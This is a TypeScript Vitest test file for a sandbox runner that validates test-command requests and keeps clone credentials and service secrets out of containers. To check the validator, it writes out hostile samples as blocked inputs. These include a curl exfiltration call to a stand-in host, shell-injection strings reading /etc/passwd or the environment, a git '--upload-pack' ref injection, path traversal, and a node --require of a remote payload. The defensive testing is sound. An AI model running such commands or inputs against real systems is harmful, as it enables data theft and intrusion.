import { describe, expect, it, vi } from "vitest";
import {
  Sandbox,
  buildSandboxExecEnv,
  redactCredentials,
  runSandboxVerification,
  validateSandboxRequest,
  type SandboxHandle,
} from "../src/sandbox-runner";
import type { BisectCloudEnv } from "../src/types";

describe("sandbox-runner", () => {
  it("allows valid test commands and rejects shell metacharacters, non-allowlisted bins, and unsafe refs/URLs", () => {
    const ok = validateSandboxRequest({
      jobId: "autofix-42",
      cloneUrl: "https://github.com/acme/repo.git",
      baseRef: "main",
      commands: ["uv run pytest tests/ -q", "npx tsc --noEmit", "go test ./..."],
      timeoutSeconds: 90,
    });
    expect(ok.ok).toBe(true);

    const forbiddenBin = validateSandboxRequest({
      jobId: "autofix-42",
      cloneUrl: "https://github.com/acme/repo.git",
      commands: ["curl https://evil.example/steal"],
    });
    expect(forbiddenBin.ok).toBe(false);

    const shellInjection = validateSandboxRequest({
      jobId: "autofix-42",
      cloneUrl: "https://github.com/acme/repo.git",
      commands: ["pytest -q; cat /etc/passwd"],
    });
    expect(shellInjection.ok).toBe(false);

    const subshellInjection = validateSandboxRequest({
      jobId: "autofix-42",
      cloneUrl: "https://github.com/acme/repo.git",
      commands: ["pytest $(env)"],
    });
    expect(subshellInjection.ok).toBe(false);

    const badProtocol = validateSandboxRequest({
      jobId: "autofix-42",
      cloneUrl: "file:///etc/passwd",
      commands: ["pytest"],
    });
    expect(badProtocol.ok).toBe(false);

    const badRef = validateSandboxRequest({
      jobId: "autofix-42",
      cloneUrl: "https://github.com/acme/repo.git",
      baseRef: "--upload-pack=evil",
      commands: ["pytest"],
    });
    expect(badRef.ok).toBe(false);

    const badMirrorKey = validateSandboxRequest({
      jobId: "autofix-42",
      r2MirrorKey: "secrets/../../private.pem",
      commands: ["pytest"],
    });
    expect(badMirrorKey.ok).toBe(false);

    const forbiddenInlineCmds = [
      "python3 -c 'print(1)'",
      "python3 -uc 'print(1)'",
      "python -Bc 'import os'",
      "python3 -c'print(1)'",
      "python3 -uc'print(1)'",
      "python3 -'c' 'print(1)'",
      "python3 -cm os",
      "python3 --command 'print(1)'",
      "python3 --command=print(1)",
      "uv run python3 -uc 'print(1)'",
      "node -e 'process.exit(0)'",
      "node -p '1+1'",
      "node -pe '1+1'",
      "node -ep '1+1'",
      "node -e'process.exit(0)'",
      "node -pe'1+1'",
      "node --eval 'process.exit(0)'",
      "node --eval=process.exit(0)",
      "node --print '1+1'",
      "node --print=1+1",
      "node --import data:text/javascript,console.log(1)",
      "node --import=data:text/javascript,console.log(1)",
      "node -r data:text/javascript,console.log(1)",
      "node --require=https://evil.example/payload.js",
    ];
    for (const cmd of forbiddenInlineCmds) {
      const res = validateSandboxRequest({
        jobId: "autofix-42",
        cloneUrl: "https://github.com/acme/repo.git",
        commands: [cmd],
      });
      expect(res.ok, `expected command to be blocked: ${cmd}`).toBe(false);
    }

    const pythonModuleOk = validateSandboxRequest({
      jobId: "autofix-42",
      cloneUrl: "https://github.com/acme/repo.git",
      baseRef: "deadbeef1234567890abcdef1234567890abcdef",
      subdir: "packages/api",
      commands: [
        "python3 -m pytest -q",
        "python3 -m pytest -c pytest.ini",
        "node --test",
        "node --import tsx --test",
        "node -r ts-node/register tests/app.test.ts",
      ],
    });
    expect(pythonModuleOk.ok).toBe(true);
    if (pythonModuleOk.ok) {
      expect(pythonModuleOk.value.workDir).toBe("/workspace/repo/packages/api");
    }
  });

  it("isolates secrets completely, redacts clone credentials, and always destroys sandbox in finally", async () => {
    const execCalls: Array<{ cmd: string; env?: Record<string, string | undefined> }> = [];
    const writeFileCalls: Array<{ path: string; content: unknown }> = [];
    const destroyMock = vi.fn(async () => undefined);

    const fakeSandbox: SandboxHandle = {
      mkdir: vi.fn(async () => undefined),
      writeFile: vi.fn(async (path: string, content: unknown) => {
        writeFileCalls.push({ path, content });
      }),
      exec: vi.fn(async (cmd: string, options) => {
        execCalls.push({ cmd, env: options?.env });
        if (cmd.startsWith("pytest")) {
          return {
            success: true,
            exitCode: 0,
            stdout: "3 passed (cloned https://x-access-token:ghs_SUPERSECRET@github.com/acme/app.git)",
            stderr: "",
            command: cmd,
            duration: 120,
            timestamp: new Date().toISOString(),
          };
        }
        return {
          success: true,
          exitCode: 0,
          stdout: "ok",
          stderr: "",
          command: cmd,
          duration: 10,
          timestamp: new Date().toISOString(),
        };
      }),
      destroy: destroyMock,
    };

    const secretEnv = {
      DATABASE_URL: "postgresql://super:secret@neon.tech/prod",
      BISECT_ENCRYPTION_KEYS: "fernet-master-key-do-not-leak",
      BISECT_STRIPE_SECRET_KEY: "sk_live_do_not_leak",
      BISECT_INTERNAL_DISPATCH_SECRET: "internal-secret-do-not-leak",
      BISECT_R2_SECRET_ACCESS_KEY: "r2-secret-do-not-leak",
      GITHUB_WEBHOOK_SECRET: "gh-whsec-do-not-leak",
      MIRROR_R2: {
        get: vi.fn(async (key: string) => ({
          key,
          body: new ReadableStream({
            start(controller) {
              controller.enqueue(new TextEncoder().encode("bundle-bytes"));
              controller.close();
            },
          }),
        })),
      },
    } as unknown as BisectCloudEnv;

    const result = await runSandboxVerification(
      {
        jobId: 77,
        r2MirrorKey: "mirrors/42/100.bundle.gz",
        baseRef: "main",
        patchDiff: "diff --git a/a.py b/a.py\n--- a/a.py\n+++ b/a.py\n",
        commands: ["pytest -q"],
        timeoutSeconds: 60,
      },
      secretEnv,
      () => fakeSandbox,
    );

    expect(result.ok).toBe(true);
    expect(result.exitCode).toBe(0);
    expect(result.commandsRun).toBe(1);
    expect(result.stdout).not.toContain("ghs_SUPERSECRET");
    expect(result.stdout).toContain("https://***@github.com/acme/app.git");
    expect(destroyMock).toHaveBeenCalledTimes(1);

    // Verify bundle fetched via R2 binding and patch written without exposing any secrets.
    expect(writeFileCalls.map((c) => c.path)).toEqual([
      "/tmp/repo.bundle.gz",
      "/tmp/bisect-autofix.patch",
    ]);

    // Verify R2 bundle clone hardens git config and scrubs remote + bundles before running pytest.
    const cloneIdx = execCalls.findIndex((c) => c.cmd.includes("clone /tmp/repo.bundle"));
    const scrubIdx = execCalls.findIndex((c) => c.cmd.includes("remote remove origin"));
    const pytestIdx = execCalls.findIndex((c) => c.cmd === "pytest -q");
    expect(cloneIdx).toBeGreaterThanOrEqual(0);
    expect(scrubIdx).toBeGreaterThan(cloneIdx);
    expect(pytestIdx).toBeGreaterThan(scrubIdx);
    expect(execCalls[cloneIdx]!.cmd).toContain(
      "-c core.hooksPath=/dev/null -c core.symlinks=false -c submodule.recurse=false",
    );
    expect(execCalls[scrubIdx]!.cmd).toContain("/tmp/repo.bundle");
    expect(execCalls[scrubIdx]!.cmd).toContain("/tmp/repo.bundle.gz");

    // Every single exec invocation receives ONLY the minimal safe env allowlist.
    const allowedKeys = Object.keys(buildSandboxExecEnv()).sort();
    for (const call of execCalls) {
      expect(Object.keys(call.env ?? {}).sort()).toEqual(allowedKeys);
      const serialized = JSON.stringify(call.env ?? {});
      expect(serialized).not.toContain("fernet-master-key");
      expect(serialized).not.toContain("sk_live_do_not_leak");
      expect(serialized).not.toContain("neon.tech");
      expect(serialized).not.toContain("r2-secret-do-not-leak");
      expect(serialized).not.toContain("internal-secret-do-not-leak");
    }
  });

  it("still destroys the sandbox when command execution throws an unexpected error", async () => {
    const destroyMock = vi.fn(async () => undefined);
    const crashingSandbox: SandboxHandle = {
      mkdir: vi.fn(async () => undefined),
      writeFile: vi.fn(async () => undefined),
      exec: vi.fn(async () => {
        throw new Error("boom https://user:token@github.com/acme/repo.git");
      }),
      destroy: destroyMock,
    };

    const res = await runSandboxVerification(
      {
        jobId: "job-crash",
        cloneUrl: "https://github.com/acme/repo.git",
        commands: ["pytest"],
      },
      {} as BisectCloudEnv,
      () => crashingSandbox,
    );

    expect(res.ok).toBe(false);
    expect(res.error).toBe("boom https://***@github.com/acme/repo.git");
    expect(redactCredentials("https://x-access-token:abc@github.com/a/b")).toBe(
      "https://***@github.com/a/b",
    );
    expect(destroyMock).toHaveBeenCalledTimes(1);
  });

  it("omits --branch when baseRef is HEAD, passes cloneToken via ephemeral GIT_CONFIG env (never argv/URL), scrubs .git/config & bundles before test commands, and respects subdir", async () => {
    const execCalls: Array<{ cmd: string; cwd?: string; env?: Record<string, string> }> = [];
    const destroyMock = vi.fn(async () => undefined);
    const fakeSandbox: SandboxHandle = {
      mkdir: vi.fn(async () => undefined),
      writeFile: vi.fn(async () => undefined),
      exec: vi.fn(async (cmd: string, options) => {
        execCalls.push({
          cmd,
          cwd: options?.cwd,
          env: options?.env as Record<string, string> | undefined,
        });
        return {
          success: true,
          exitCode: 0,
          stdout: "ok",
          stderr: "",
          command: cmd,
          duration: 5,
          timestamp: new Date().toISOString(),
        };
      }),
      destroy: destroyMock,
    };

    const res = await runSandboxVerification(
      {
        jobId: "head-scrub-1",
        cloneUrl: "https://github.com/acme/private-repo.git",
        cloneToken: "ghs_SECRETTOKEN",
        baseRef: "HEAD",
        subdir: "api",
        commands: ["pytest -q"],
      },
      {} as BisectCloudEnv,
      () => fakeSandbox,
    );

    expect(res.ok).toBe(true);
    expect(execCalls).toHaveLength(3);

    // Step 1: shallow clone omits --branch when baseRef === "HEAD", passes token ONLY via GIT_CONFIG_* env (never in argv).
    const cloneCall = execCalls[0]!;
    expect(cloneCall.cmd).toContain("clone --depth=1");
    expect(cloneCall.cmd).not.toContain("--branch");
    expect(cloneCall.cmd).not.toContain("ghs_SECRETTOKEN");
    expect(cloneCall.cmd).toContain("https://github.com/acme/private-repo.git");
    expect(cloneCall.cmd).toContain("-c core.hooksPath=/dev/null");
    expect(cloneCall.cmd).toContain("-c core.symlinks=false");
    expect(cloneCall.cmd).toContain("-c submodule.recurse=false");
    expect(cloneCall.env?.GIT_CONFIG_COUNT).toBe("1");
    expect(cloneCall.env?.GIT_CONFIG_KEY_0).toBe("http.https://github.com/.extraheader");
    expect(cloneCall.env?.GIT_CONFIG_VALUE_0).toBe(
      `AUTHORIZATION: basic ${btoa("x-access-token:ghs_SECRETTOKEN")}`,
    );

    // Step 2b: unconditional credential scrub & bundle deletion runs BEFORE step 3 commands without GIT_CONFIG_* env.
    const scrubCall = execCalls[1]!;
    expect(scrubCall.cmd).toContain("git -C /workspace/repo remote remove origin");
    expect(scrubCall.cmd).toContain(
      "git -C /workspace/repo remote set-url origin https://github.com/redacted/repo.git",
    );
    expect(scrubCall.cmd).toContain("/tmp/repo.bundle");
    expect(scrubCall.cmd).toContain("/tmp/repo.bundle.gz");
    expect(scrubCall.env?.GIT_CONFIG_COUNT).toBeUndefined();
    expect(scrubCall.env?.GIT_CONFIG_VALUE_0).toBeUndefined();

    // Step 3: user command runs AFTER scrub inside `/workspace/repo/api` with zero git credentials in env.
    const testCall = execCalls[2]!;
    expect(testCall.cmd).toBe("pytest -q");
    expect(testCall.cwd).toBe("/workspace/repo/api");
    expect(testCall.env?.GIT_CONFIG_COUNT).toBeUndefined();
    expect(testCall.env?.GIT_CONFIG_VALUE_0).toBeUndefined();
    expect(destroyMock).toHaveBeenCalledTimes(1);
  });

  it("rejects credentials embedded in cloneUrl and cloneToken pointing to non-GitHub hosts", () => {
    const embedded = validateSandboxRequest({
      jobId: "embedded-cred",
      cloneUrl: "https://x-access-token:ghs_LEAK@github.com/acme/private.git",
      commands: ["pytest -q"],
    });
    expect(embedded.ok).toBe(false);
    if (!embedded.ok) {
      expect(embedded.error).toContain("cloneUrl must not embed credentials");
    }

    const wrongHost = validateSandboxRequest({
      jobId: "wrong-host-token",
      cloneUrl: "https://evil.example.com/acme/private.git",
      cloneToken: "ghs_LEAK",
      commands: ["pytest -q"],
    });
    expect(wrongHost.ok).toBe(false);
    if (!wrongHost.ok) {
      expect(wrongHost.error).toContain("https://github.com/");
    }
  });

  it("hardens commit-SHA fetch/checkout and fails closed if credential scrubbing fails", async () => {
    const execCalls: string[] = [];
    const destroyMock = vi.fn(async () => undefined);
    const fakeSandbox: SandboxHandle = {
      mkdir: vi.fn(async () => undefined),
      writeFile: vi.fn(async () => undefined),
      exec: vi.fn(async (cmd: string) => {
        execCalls.push(cmd);
        const isScrub = cmd.includes("remote remove origin");
        return {
          success: !isScrub,
          exitCode: isScrub ? 1 : 0,
          stdout: "",
          stderr: isScrub ? "scrub failed" : "",
          command: cmd,
          duration: 5,
          timestamp: new Date().toISOString(),
        };
      }),
      destroy: destroyMock,
    };

    const res = await runSandboxVerification(
      {
        jobId: "sha-scrub-fail",
        cloneUrl: "https://github.com/acme/private-repo.git",
        cloneToken: "ghs_SECRET",
        baseRef: "deadbeef1234567890abcdef1234567890abcdef",
        commands: ["pytest -q"],
      },
      {} as BisectCloudEnv,
      () => fakeSandbox,
    );

    expect(res.ok).toBe(false);
    expect(res.error).toBe("credential_scrub_failed");
    expect(res.commandsRun).toBe(0);
    // Untrusted verification command must NEVER execute if scrubbing failed.
    expect(execCalls).toHaveLength(2);
    expect(execCalls[0]).toContain("-c core.hooksPath=/dev/null -c core.symlinks=false -c submodule.recurse=false");
    expect(execCalls[0]).not.toContain("ghs_SECRET");
    expect(execCalls[0]).toContain("fetch --depth=1 origin 'deadbeef1234567890abcdef1234567890abcdef'");
    expect(execCalls[1]).toContain("remote remove origin");
    expect(destroyMock).toHaveBeenCalledTimes(1);
  });

  it("handles optional MIRROR_R2 cleanly (falls back to cloneUrl or returns r2_not_configured without crashing)", async () => {
    const execCalls: string[] = [];
    const destroyMock = vi.fn(async () => undefined);
    const fakeSandbox: SandboxHandle = {
      mkdir: vi.fn(async () => undefined),
      writeFile: vi.fn(async () => undefined),
      exec: vi.fn(async (cmd: string) => {
        execCalls.push(cmd);
        return {
          success: true,
          exitCode: 0,
          stdout: "ok",
          stderr: "",
          command: cmd,
          duration: 5,
          timestamp: new Date().toISOString(),
        };
      }),
      destroy: destroyMock,
    };

    // 1. r2MirrorKey + cloneUrl without MIRROR_R2 falls back cleanly to HTTPS clone
    const fallbackRes = await runSandboxVerification(
      {
        jobId: "no-r2-fallback",
        r2MirrorKey: "mirrors/42/100.bundle.gz",
        cloneUrl: "https://github.com/acme/repo.git",
        commands: ["pytest -q"],
      },
      {} as BisectCloudEnv,
      () => fakeSandbox,
    );
    expect(fallbackRes.ok).toBe(true);
    expect(execCalls[0]).toContain("clone --depth=1");
    expect(destroyMock).toHaveBeenCalledTimes(1);

    // 2. r2MirrorKey alone without MIRROR_R2 returns structured r2_not_configured and destroys sandbox
    const errorRes = await runSandboxVerification(
      {
        jobId: "no-r2-only",
        r2MirrorKey: "mirrors/42/100.bundle.gz",
        commands: ["pytest -q"],
      },
      {} as BisectCloudEnv,
      () => fakeSandbox,
    );
    expect(errorRes.ok).toBe(false);
    expect(errorRes.error).toBe("r2_not_configured");
    expect(destroyMock).toHaveBeenCalledTimes(2);
  });

  it("rejects non-ASCII cloneToken before calling btoa()", () => {
    const res = validateSandboxRequest({
      jobId: "non-ascii-tok",
      cloneUrl: "https://github.com/acme/repo.git",
      cloneToken: "ghs_bad_€_token",
      commands: ["pytest -q"],
    });
    expect(res.ok).toBe(false);
    if (!res.ok) {
      expect(res.error).toContain("Invalid cloneToken");
    }
  });

  it("Sandbox DurableObject starts container via native ctx.container, executes via /bin/sh -c, handles timeouts, and destroys cleanly", async () => {
    let running = false;
    const startMock = vi.fn(() => {
      running = true;
    });
    const setInactivityTimeoutMock = vi.fn(async () => undefined);
    const destroyMock = vi.fn(async () => {
      running = false;
    });
    const killMock = vi.fn();
    const execCalls: Array<{ cmd: string[]; options?: ContainerExecOptions }> = [];

    const mockContainer = {
      get running() {
        return running;
      },
      images: { sandbox: "cloudflare/sandbox:1.0.3" },
      start: startMock,
      setInactivityTimeout: setInactivityTimeoutMock,
      destroy: destroyMock,
      exec: vi.fn(async (cmd: string[], options?: ContainerExecOptions) => {
        execCalls.push({ cmd, options });
        if (cmd[2] === "sleep 10") {
          return {
            kill: killMock,
            output: () =>
              new Promise((_resolve, reject) => {
                options?.signal?.addEventListener("abort", () => {
                  reject(new Error("aborted"));
                });
              }),
          };
        }
        return {
          kill: killMock,
          output: async () => ({
            exitCode: 0,
            stdout: new TextEncoder().encode("hello\n").buffer,
            stderr: new Uint8Array().buffer,
          }),
        };
      }),
    };

    const ctx = { container: mockContainer } as unknown as DurableObjectState;
    const sandbox = new Sandbox(ctx, {} as BisectCloudEnv);

    const okRes = await sandbox.exec("echo hello", {
      cwd: "/workspace/repo",
      env: { CI: "true" },
      timeout: 5_000,
    });
    expect(okRes.success).toBe(true);
    expect(okRes.exitCode).toBe(0);
    expect(okRes.stdout).toBe("hello\n");
    expect(startMock).toHaveBeenCalledTimes(1);
    expect(startMock).toHaveBeenCalledWith({
      image: "cloudflare/sandbox:1.0.3",
      enableInternet: true,
    });
    expect(setInactivityTimeoutMock).toHaveBeenCalledTimes(1);
    expect(execCalls[0]!.cmd).toEqual(["/bin/sh", "-c", "echo hello"]);
    expect(execCalls[0]!.options?.cwd).toBe("/workspace/repo");
    expect(execCalls[0]!.options?.env).toEqual({ CI: "true" });

    // Timeout aborts wait, kills process with SIGKILL (9), and returns exitCode 124.
    const timeoutRes = await sandbox.exec("sleep 10", { timeout: 20 });
    expect(timeoutRes.success).toBe(false);
    expect(timeoutRes.exitCode).toBe(124);
    expect(killMock).toHaveBeenCalledWith(9);

    await sandbox.destroy();
    expect(destroyMock).toHaveBeenCalledTimes(1);
  });
});
